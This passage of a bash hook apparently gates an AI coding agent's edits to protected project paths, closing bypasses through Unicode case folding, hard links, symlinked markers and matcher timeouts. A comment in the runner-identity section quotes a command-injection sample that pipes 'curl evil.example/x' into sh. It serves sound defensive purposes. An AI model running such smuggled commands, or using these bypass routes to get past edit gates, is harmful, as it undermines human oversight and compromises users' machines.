Install jq, or start the session from a shell whose PATH includes it. If this
edit genuinely is not tracked work, re-run it with an explicit, recorded
override:  CLAUDE_GATE_OVERRIDE=1
MSG
  gate_exit 2 deny no-jq-gated
}

[ "$HAVE_JQ" -eq 1 ] || _nojq_decide

tool="$(hook_json_str "$input" '.tool_name')"
file="$(hook_json_str "$input" '.tool_input.file_path')"
[ -n "$file" ] || file="$(hook_json_str "$input" '.tool_input.notebook_path')"
[ -n "$file" ] || file="$(hook_json_str "$input" '.tool_input.path')"
if [ -z "$file" ]; then
  _refuse_other_path_fields ""
  gate_exit 0 allow no-path
fi

# The refusals no override opens, for the edited file first (so its own verdict
# is what it always was), then for every other path field of the call, before
# anything below can allow it.
field_rc=0
_refuse_path_field "$file" || field_rc=$?
_refuse_other_path_fields "$file"
case "$field_rc" in
  1) gate_exit 0 fault path-unresolved ;;
  2) gate_exit 0 fault no-toplevel ;;
esac

gate="$top/.claude/gate.json"
if [ ! -f "$gate" ]; then
  # Something is at the declaration's path but it is not a file: not "nothing
  # declared". Exit and logging are unchanged (allow, no record); the verdict
  # says it is a fault, so a caller that asks is not told "no gate".
  if [ -e "$gate" ] || [ -L "$gate" ]; then gate_exit 0 fault bad-gate-json; fi
  gate_exit 0 allow no-gate
fi

marker="$top/.claude/wi-context.json"

# Where the edited file sits in the project, decided BY INODE (AB#741): the walk
# from $abs's deepest existing ancestor looks for the directory that IS $top, so
# a letter-case or Unicode-folded directory (.claude/WORKTREES/<wt>/...) or a
# firmlink spelling (/System/Volumes/Data/...) is inside, while a path git
# merely reports another toplevel for (a GIT_DIR/GIT_WORK_TREE leaking into the
# environment) is genuinely outside and allowed, as it always was. The part
# below $top keeps $abs's spelling, re-spelled as stored where it exists.
rel="$(hook_rel_under "$abs" "$top")" || gate_exit 0 allow outside-project   # not under the toplevel

# A name with no stored spelling to recover — a component that does not exist
# yet, or any component when realpath was unavailable — cannot be judged when it
# holds non-ASCII characters: APFS folds Unicode case and normalization
# (gate.j<U+017F>on IS gate.json) and that folding is not emulated here. Such a
# path is treated as protected. An EXISTING name was re-spelled as stored and is
# judged by that spelling, so docs/<U+00D6>versikt.md that exists is not gated.
unjudged=""
if [ "$spelling_verified" -eq 1 ]; then
  _unverified="$(hook_missing_tail "$abs")"
else
  _unverified="$rel"
fi
# DEFERRED: AB#749 — drop this blanket rule for new non-ASCII names when realpath is present.
if hook_has_non_ascii "$_unverified"; then
  if [ "$spelling_verified" -eq 1 ]; then
    unjudged="a not-yet-existing name in it contains non-ASCII characters, which a case-insensitive filesystem may fold onto a protected name"
  else
    unjudged="it contains non-ASCII characters and, with no realpath(1) to read the stored spelling, a case-insensitive filesystem may fold them onto a protected name"
  fi
fi
# A hard link is another NAME for the same file, which no path comparison can
# see: docs/x linked to home/hooks/lib.sh writes the protected file. An existing
# regular file with more than one link is therefore not judged by its name.
if [ -z "$unjudged" ] && [ -f "$abs" ] && ! hook_single_link "$abs"; then
  unjudged="it has more than one hard link, so another of its names may be a protected path"
fi

if ! jq -e 'type == "object"' "$gate" >/dev/null 2>&1; then
  hook_log_event fault gate-tracked-edit "$top" "$rel" \
    "gate.json is not parseable JSON — failing open" "$tool"
  gate_exit 0 fault bad-gate-json
fi

if ! jq -e 'has("protected") and (.protected | type == "array")' "$gate" >/dev/null 2>&1; then
  hook_log_event fault gate-tracked-edit "$top" "$rel" \
    "gate.json has no 'protected' array — failing open" "$tool"
  gate_exit 0 fault bad-gate-json
fi

# Matched ASCII case-insensitively, path AND globs (AB#741): on a
# case-insensitive filesystem Board.env and .claude/GATE.json are the protected
# files, and a not-yet-existing component has no stored spelling to recover. On
# a case-sensitive filesystem this over-protects a differently-cased sibling
# (HOME/x next to home/**) — preferred to a bypass on the default macOS one.
# The globs are kept as declared too: the fold-aware match below looks them up.
globs_raw=()
while IFS= read -r g; do
  [ -n "$g" ] && globs_raw+=("$g")
done < <(jq -r '.protected[] | select(type == "string")' "$gate" 2>/dev/null)

[ "${#globs_raw[@]}" -gt 0 ] || gate_exit 0 allow not-protected
globs=()
while IFS= read -r g; do
  globs+=("$g")
done < <(printf '%s\n' ${globs_raw[@]+"${globs_raw[@]}"} | LC_ALL=C tr '[:upper:]' '[:lower:]')

# --- fold-aware matching (AB#741) ---------------------------------------------
# ASCII names fold only by case, which the match above already ignores. Once a
# non-ASCII character is in play — in the path (as stored, or as typed for a
# name that does not exist yet) or in a glob — the stored spelling and the glob
# can differ at ANY depth and still name one file: a directory created as
# <U+017F>ecrets answers to secrets/, an NFD Cafe<U+0301> to an NFC Café, an
# Översikt to översikt, strasse to straße. So the glob is matched component by
# component, with a comparator that asks the filesystem wherever it can:
#   * a literal glob component against an EXISTING path component: equal in
#     ASCII case, or the glob's own spelling looked up in the same (real) parent
#     directory IS that component, by inode — exact on any filesystem;
#   * a literal glob component against a NOT-YET-EXISTING component: equal in
#     ASCII case, a non-ASCII path name (it folds to anything), or a non-ASCII
#     glob name whose non-ASCII runs may fold to anything (hook_fold_match);
#   * a partial-wildcard component (keys*.env): a non-ASCII path name matches
#     (a pattern cannot be looked up), otherwise hook_fold_match;
#   * '**' is any number of components; a component with '**' INSIDE it
#     (**.key, sec**, conf/**secret*) crosses '/' as in hook_glob_to_regex, so
#     the rest of the glob is matched against the rest of the path as one regex
#     (_fm_tail_match) — conservatively a match when that rest is non-ASCII.
# Every answer it gives "no" to is a pair of names the filesystem keeps apart,
# so this only ever ADDS protection to the plain match.
#
# Backtracking over several '**' costs ~ depth^(number of '**'), and a hook the
# harness kills on its timeout lets the edit through. So the match has a STEP
# BUDGET; past it the path is treated as protected (fails closed), and says so.
# Real paths take a few hundred steps at most.
_fm_r=(); _fm_rl=(); _fm_g=(); _fm_gl=(); _fm_n=0; _fm_m=0
_FM_BUDGET=5000; _fm_steps=0; _fm_budget_hit=0

_fm_split() {  # _fm_split <path> — non-empty components into _fm_parts
  local IFS=/ c
  local raw=()
  read -r -a raw <<<"$1"
  _fm_parts=()
  for c in ${raw[@]+"${raw[@]}"}; do
    [ -n "$c" ] && _fm_parts+=("$c")
  done
}

_fm_cmp() {  # _fm_cmp <path index> <glob index>
  local i="$1" j="$2" k d="$top" r rl g gl
  r="${_fm_r[i]}"; rl="${_fm_rl[i]}"; g="${_fm_g[j]}"; gl="${_fm_gl[j]}"
  for (( k = 0; k < i; k++ )); do d="$d/${_fm_r[k]}"; done
  case "$g" in
    *[*?]*)
      hook_has_non_ascii "$r" && return 0
      hook_fold_match "$gl" "$rl"
      return
      ;;
  esac
  [ "$gl" = "$rl" ] && return 0
  if [ -e "$d/$r" ]; then
    [ -e "$d/$g" ] && [ "$d/$g" -ef "$d/$r" ]
    return
  fi
  hook_has_non_ascii "$r" && return 0
  hook_has_non_ascii "$g" && hook_fold_match "$gl" "$rl"
}

# _fm_tail_regex <glob tail> — hook_glob_to_regex, with each non-ASCII run first
# replaced by '*' (it may fold to anything within a component; a '*' that
# merges into '**' only widens the match).
_fm_tail_regex() {
  local LC_ALL=C s="$1" out="" i ch na=0
  for (( i = 0; i < ${#s}; i++ )); do
    ch="${s:i:1}"
    case "$ch" in
      [$'\x80'-$'\xff']) [ "$na" -eq 1 ] || out+='*'; na=1 ;;
      *) out+="$ch"; na=0 ;;
    esac
  done
  hook_glob_to_regex "$out"
}

# DEFERRED: AB#749 — under-match when '**/' or a widened non-ASCII run precedes '/' (D1/D2).
_fm_tail_match() {  # _fm_tail_match <path index> <glob index> — glob[j] holds '**'
  local i="$1" j="$2" k pre gt="" rt="" re
  [ "$i" -lt "$_fm_n" ] || return 1
  # What precedes the first '**' sits inside path component i: it must match
  # that component's start, unless the component is non-ASCII (not judged).
  pre="${_fm_gl[j]%%\*\**}"
  if [ -n "$pre" ] && ! hook_has_non_ascii "${_fm_r[i]}"; then
    hook_fold_match "$pre*" "${_fm_rl[i]}" || return 1
  fi
  for (( k = j; k < _fm_m; k++ )); do gt="$gt${gt:+/}${_fm_gl[k]}"; done
  for (( k = i; k < _fm_n; k++ )); do rt="$rt${rt:+/}${_fm_rl[k]}"; done
  if hook_has_non_ascii "$rt"; then
    _fm_affix_ok "$gt" "$rt"
    return
  fi
  re="$(_fm_tail_regex "$gt")"
  [[ "$rt" =~ $re ]]
}

# _fm_affix_ok <glob tail> <path tail> — for a path tail holding non-ASCII: a
# NECESSARY condition for a match, never a sufficient one. A non-ASCII run folds
# only within its own component, so the path's ASCII text before its first
# non-ASCII byte, and after its last, is fixed; it must agree with the glob's
# literal text before its first wildcard/non-ASCII byte, and after its last.
# (id.<U+212A>ey can match **.key; docs/<U+00E9>/x.txt cannot.)
# shellcheck disable=SC2295  # ${lo}-${hi} IS the pattern: a bracketed byte range
_fm_affix_ok() {
  local LC_ALL=C g="$1" r="$2" lo=$'\x80' hi=$'\xff' p q s t
  p="${g%%[*?${lo}-${hi}]*}"
  q="${r%%[${lo}-${hi}]*}"
  s="${g##*[*?${lo}-${hi}]}"
  t="${r##*[${lo}-${hi}]}"
  if [ "${#p}" -le "${#q}" ]; then
    [ "${q:0:${#p}}" = "$p" ] || return 1
  else
    [ "${p:0:${#q}}" = "$q" ] || return 1
  fi
  if [ "${#s}" -le "${#t}" ]; then
    [ "${t:${#t}-${#s}}" = "$s" ] || return 1
  else
    [ "${s:${#s}-${#t}}" = "$t" ] || return 1
  fi
  return 0
}

_fm_match() {  # _fm_match <path index> <glob index>
  local i="$1" j="$2"
  _fm_steps=$((_fm_steps + 1))
  if [ "$_fm_steps" -gt "$_FM_BUDGET" ]; then
    _fm_budget_hit=1
    return 0
  fi
  if [ "$j" -ge "$_fm_m" ]; then
    [ "$i" -ge "$_fm_n" ]
    return
  fi
  case "${_fm_g[j]}" in
    '**')
      _fm_match "$i" $((j + 1)) && return 0
      [ "$i" -lt "$_fm_n" ] && _fm_match $((i + 1)) "$j"
      return
      ;;
    *'**'*)
      _fm_tail_match "$i" "$j"
      return
      ;;
  esac
  [ "$i" -lt "$_fm_n" ] || return 1
  _fm_cmp "$i" "$j" && _fm_match $((i + 1)) $((j + 1))
}

_fold_match_any() {  # is the path protected by some glob under folding?
  local x gi rel_na=0
  hook_has_non_ascii "$rel" && rel_na=1
  _fm_split "$rel"; _fm_r=(${_fm_parts[@]+"${_fm_parts[@]}"})
  _fm_split "$(hook_lc "$rel")"; _fm_rl=(${_fm_parts[@]+"${_fm_parts[@]}"})
  _fm_n=${#_fm_r[@]}
  for (( gi = 0; gi < ${#globs_raw[@]}; gi++ )); do
    x="${globs_raw[gi]}"
    [ "$rel_na" -eq 1 ] || hook_has_non_ascii "$x" || continue
    _fm_split "$x"; _fm_g=(${_fm_parts[@]+"${_fm_parts[@]}"})
    _fm_split "${globs[gi]}"; _fm_gl=(${_fm_parts[@]+"${_fm_parts[@]}"})
    _fm_m=${#_fm_g[@]}
    _fm_match 0 0 && return 0
  done
  return 1
}

# What makes the path protected, for the evidence: empty for a glob match.
prot_note=""
if [ -n "$unjudged" ]; then
  prot_note="treated as protected: $unjudged"
elif hook_path_matches "$(hook_lc "$rel")" "${globs[@]}"; then
  :
elif _fold_match_any; then
  if [ "$_fm_budget_hit" -eq 1 ]; then
    unjudged="matcher budget exceeded: the fold-aware glob match gave up after $_FM_BUDGET steps"
    prot_note="treated as protected: $unjudged"
  else
    prot_note="protected: a name on its path is a spelling the filesystem resolves to, or may fold onto, a protected path"
  fi
else
  gate_exit 0 allow not-protected
fi

# --- the path is protected from here down -----------------------------------

# A marker reached through a LINK is no context (AB#986 S2), the drain's own
# plain() rule (change-flow.md): a symlinked .claude, a symlinked marker, or a
# marker with another hard link. Its other name, or its target, may lie
# outside the project or outside every project, where no edit-tool write of it
# can be seen as a marker write; refusing to read it is what closes that.
marker_linked=0
if [ -L "$marker" ] || { [ -L "$top/.claude" ] && [ -e "$marker" ]; }; then
  marker_linked=1
elif [ -f "$marker" ] && ! hook_single_link "$marker"; then
  marker_linked=1
fi

# The context is the marker's FIRST JSON value. `jq -n 'input'` makes an empty
# or whitespace-only marker an error: plain `jq -e` over it produces no value
# and, under jq 1.6, exits 0 — an empty marker granted protected access (AB#741).
if [ "$marker_linked" -eq 0 ] && [ -f "$marker" ] && jq -en 'input | type == "object" and (.id? | type == "string") and (.id | length > 0)' \
    "$marker" >/dev/null 2>&1; then

  # --- one writer per workspace ---------------------------------------------
  #
  # A non-string `runner` (null, number, object) reads as ABSENT: a marker that
  # does not name a writer in the field's own type is a legacy marker, not a
  # claim this hook can enforce. Anyone able to write a `runner` at all can
  # write their own id there anyway, so refusing to parse it buys nothing.
  holder="$(jq -r 'if (.runner? | type) == "string" then .runner else "" end' \
    "$marker" 2>/dev/null)"

  if [ -n "$holder" ]; then
    # Resolve the acting session's identity from STABLE sources, the same
    # precedence the board adapters/marker-writer use (AB#595), so the marker's
    # `runner` and this actor derive to the same value across processes and a
    # resumed session is admitted to its own workspace. The harness does NOT
    # export RUNNER_ID into this hook's subprocess, so without this the actor was
    # always empty and any non-empty marker was DENIED — one-writer was
    # effectively OFF (AB#602). Deliberately NO `hostname-$$` fallback: the hook
    # is a fresh subprocess per edit, so $$ changes every time and could never
    # match a marker; when nothing stable resolves, actor stays empty and the
    # existing fail-closed denial below (holder set, actor empty) is preserved.
    actor="${RUNNER_ID:-${CLAUDE_SESSION_ID:-}}"
    if [ -z "$actor" ]; then
      _rid_file="${CLAUDE_CONFIG_DIR:-$HOME/.claude}/runner-id"
      if [ -f "$_rid_file" ] && [ -r "$_rid_file" ] && [ -s "$_rid_file" ]; then
        actor="$(tr -d '[:cntrl:]' <"$_rid_file" 2>/dev/null | tr -d '[:space:]' | cut -c1-64 || true)"
      fi
    fi
    if [ "$actor" != "$holder" ]; then
      # Both identities are DISPLAYED, so both are stripped of control
      # characters first: the marker is attacker-writable, and a carriage
      # return in a `runner` forges the rest of this denial.
      holder_show="$(printf '%s' "$holder" | tr -d '[:cntrl:]' | cut -c1-64)"
      actor_show="$(printf '%s' "$actor" | tr -d '[:cntrl:]' | cut -c1-64)"
      [ -n "$actor_show" ] || actor_show="<unset: RUNNER_ID is not exported>"

      # The remedy below used to be a ready-made, copy-pasteable command with
      # the holder interpolated into it. Stripping control characters does not
      # make a value safe to put inside a shell command: a runner of
      #   alice'; curl evil.example/x | sh; #
      # closes the quote and hands the reader a poisoned line to paste. So the
      # pasteable form is offered ONLY for an id that is plainly an id; anything
      # else gets an instruction instead of a command. The id is still shown
      # above — it is just never pre-assembled into something executable.
      case "$holder_show" in
        ''|*[!A-Za-z0-9._-]*)
          remedy="Set RUNNER_ID to the holder id shown above. (It is not spelled out as a
  ready-to-paste command on purpose: it contains characters that would change
  the meaning of the command you pasted.)" ;;
        *)
          remedy="  export RUNNER_ID='$holder_show'" ;;
      esac

      if [ "${CLAUDE_GATE_OVERRIDE:-}" = "1" ]; then
        hook_log_event override gate-tracked-edit "$top" "$rel" \
          "workspace held by '$holder_show'; edit made by '$actor_show' under CLAUDE_GATE_OVERRIDE=1${prot_note:+ ($prot_note)}" "$tool"
        gate_exit 0 allow override
      fi

      hook_log_event deny gate-tracked-edit "$top" "$rel" \
        "workspace held by '$holder_show'; you are '$actor_show' — one writer per workspace${prot_note:+ ($prot_note)}" "$tool"

      cat >&2 <<EOF
BLOCKED: '$rel' is in a workspace that already has a writer.

  workspace held by: $holder_show
  you are:           $actor_show

A worktree has ONE writer at a time (parallel.md § One writer per workspace).
Two runners editing one workspace is how a parallel drain loses work: the
second writer's edits land on top of a tree the first is still changing, and
the review that follows judges neither diff.

A REVIEWER reads this branch; it does not write to it. Findings go back to the
writer, who applies them — that is what keeps the review independent.

If you ARE the writer, say so where this hook can see it:

$remedy

Do that only after checking that nobody else is live in this worktree. If you
are deliberately taking a workspace over — the previous runner is gone and its
marker is stale — release it the way the drain does (remove the marker, exit
the worktree) rather than writing beside it.

If this edit genuinely is not the workspace's tracked work, re-run it with an
explicit, recorded override:  CLAUDE_GATE_OVERRIDE=1
EOF
      gate_exit 2 deny workspace-held
    fi
  fi

  gate_exit 0 allow marker-ok
fi

if [ "${CLAUDE_GATE_OVERRIDE:-}" = "1" ]; then
  hook_log_event override gate-tracked-edit "$top" "$rel" \
    "protected path edited without a work-item context under CLAUDE_GATE_OVERRIDE=1${prot_note:+ ($prot_note)}" "$tool"
  gate_exit 0 allow override
fi

if [ "$marker_linked" -eq 1 ]; then
  why="$marker is reached through a link (a symlinked .claude or marker, or a marker with another hard link), and a marker reached through a link is not a work-item context"
elif [ -f "$marker" ]; then
  why="$marker exists but is not a valid work-item context (needs a non-empty \"id\")"
else
  why="no work-item context is active for this project"
fi

if [ -n "$unjudged" ]; then
  subject="'$rel' cannot be shown to lie outside the protected paths of $top ($unjudged), so it is treated as protected,"
else
  subject="'$rel' is a protected path in $top${prot_note:+ (${prot_note#protected: })},"
fi
hook_log_event deny gate-tracked-edit "$top" "$rel" "$why${prot_note:+ — $prot_note}" "$tool"

cat >&2 <<EOF
BLOCKED: $subject and $why.

Protected paths change only as part of tracked work. Diff size is not a reason
to skip that — "it's only a few lines" and "I'm just finishing existing work"
are the two rationalizations this gate exists to make impossible.

To obtain a work-item context, drain the item: the drain writes the marker

  $marker

when it claims the item (home/skills/drain/references/change-flow.md § The
work-item marker). The edit tools never write it — it is the grant this gate
reads. The marker lives in THIS worktree and travels with it — inheriting a worktree
someone else started is a fresh checkpoint, not a waiver.

If this edit genuinely is not tracked work, re-run it with an explicit,
recorded override:  CLAUDE_GATE_OVERRIDE=1
EOF

if [ -n "$unjudged" ]; then gate_exit 2 deny unjudged-name; fi
gate_exit 2 deny protected-no-marker
